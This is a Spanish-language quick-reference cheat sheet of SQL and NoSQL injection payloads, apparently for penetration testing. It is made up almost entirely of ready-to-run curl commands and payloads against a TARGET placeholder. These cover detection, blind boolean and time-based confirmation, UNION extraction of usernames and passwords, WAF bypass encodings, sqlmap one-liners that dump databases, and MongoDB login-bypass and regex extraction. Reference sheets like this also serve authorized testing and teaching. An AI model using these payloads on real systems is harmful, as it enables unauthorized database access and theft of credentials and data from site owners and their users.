# SQL Injection — Payloads de Referencia Rápida

## Detección (primer contacto)
```
' OR '1'='1
" OR "1"="1
' OR 1=1--
' OR 1=1-- -
' OR 1=1#
admin'--
1' ORDER BY 1-- -
1' ORDER BY 10-- -
' UNION SELECT NULL--
' AND 1=1-- -    (vs ' AND 1=2-- - → boolean-based si hay diferencia)
```

## Boolean-based blind
```bash
# Confirmar: estas dos deben dar respuestas DIFERENTES
curl -s "TARGET?id=1' AND 1=1-- -" | wc -c
curl -s "TARGET?id=1' AND 1=2-- -" | wc -c
# Si el tamaño difiere → boolean-based SQLi confirmado
```

## Time-based blind
```bash
# MySQL
curl -s -o /dev/null -w '%{time_total}' "TARGET?id=1' AND SLEEP(5)-- -"
# PostgreSQL  
curl -s -o /dev/null -w '%{time_total}' "TARGET?id=1'; SELECT pg_sleep(5)-- -"
# MSSQL
curl -s -o /dev/null -w '%{time_total}' "TARGET?id=1'; WAITFOR DELAY '0:0:5'-- -"
# Si time_total > 5s → time-based confirmado
```

## UNION-based (extracción)
```bash
# 1. Encontrar número de columnas
curl -s "TARGET?id=1' UNION SELECT NULL-- -"         # si error → probar 2
curl -s "TARGET?id=1' UNION SELECT NULL,NULL-- -"     # si OK → 2 columnas
# 2. Encontrar columna visible
curl -s "TARGET?id=1' UNION SELECT 'MARKER1',NULL-- -"
# 3. Extraer
curl -s "TARGET?id=1' UNION SELECT username,password FROM users-- -"
curl -s "TARGET?id=1' UNION SELECT table_name,NULL FROM information_schema.tables-- -"
```

## WAF Bypass
```
# Espacios alternativos
/**/UNION/**/SELECT/**/
%09UNION%09SELECT%09
# Case mixing
uNiOn SeLeCt
# Double encoding
%2527 (= %27 = ')
# Comentarios inline
UN/**/ION SEL/**/ECT
```

## sqlmap one-liners
```bash
# Detección rápida
sqlmap -u "TARGET?param=1" --batch --level=3 --risk=2 --random-agent --threads=4 -o
# Con cookie de sesión
sqlmap -u "TARGET?param=1" --cookie="session=ABC" --batch --dbs
# POST request
sqlmap -u "TARGET" --data="user=admin&pass=test" --batch --dbs
# Dump tras confirmar
sqlmap -u "TARGET?param=1" --batch -D dbname -T users --dump --threads=4
```

## NoSQL Injection (MongoDB)
```bash
# Auth bypass
curl -s TARGET/api/login -H "Content-Type: application/json" -d '{"user":{"$ne":""},"pass":{"$ne":""}}'
# Extracción con $regex
curl -s TARGET/api/login -H "Content-Type: application/json" -d '{"user":"admin","pass":{"$regex":"^a"}}'
# $where injection
curl -s "TARGET/api/search?q[$where]=1"
```
